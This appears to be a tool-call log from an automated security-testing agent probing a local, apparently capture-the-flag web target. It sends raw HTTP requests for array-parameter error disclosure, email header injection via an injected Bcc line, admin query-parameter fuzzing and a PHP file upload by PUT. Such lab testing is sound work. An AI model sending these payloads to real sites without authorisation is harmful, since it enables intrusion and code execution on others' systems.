# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"contact_array_probe","params":{"max-body-size":2000,"packet":"POST /contact.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 37\r\nConnection: close\r\n\r\nname[]=x\u0026email[]=y\u0026message[]=z","redirect-times":0,"timeout":10},"reason":"contact.php 传数组触发 PHP 警告, 观察其代码结构行号与处理逻辑","tool_name":"do_http_request"},{"identifier":"contact_email_inject","params":{"max-body-size":2000,"packet":"POST /contact.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 94\r\nConnection: close\r\n\r\nname=t\u0026email=a@b.com%0aBcc%3A%20x%40y.com\u0026message=hi%0a%0a--%0ahello","redirect-times":0,"timeout":10},"reason":"contact.php 邮件头注入测试 (换行入 email)","tool_name":"do_http_request"},{"identifier":"admin_query_params","params":{"fuzztag":true,"max-body-size":1200,"max-requests":8,"packet":"GET /admin/?{{params(q)}} HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: probe\r\nConnection: close\r\n\r\n","redirect-times":0,"timeout":10,"variables":{"q":["admin=1","auth=1","user=admin","page=flag","action=flag","debug=1","show=all","role=admin"]}},"reason":"测试 /admin/ 是否依赖查询参数渲染真实内容","tool_name":"do_http_request"},{"identifier":"put_method_test","params":{"max-body-size":800,"packet":"PUT /test.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 16\r\nConnection: close\r\n\r\n\u003c?php echo 1; ?\u003e","redirect-times":0,"timeout":10},"reason":"测试是否允许 PUT 写入文件 (代码执行面)","tool_name":"do_http_request"}],"identifier":"probe_contact_arrays_admin_params_put"}
```

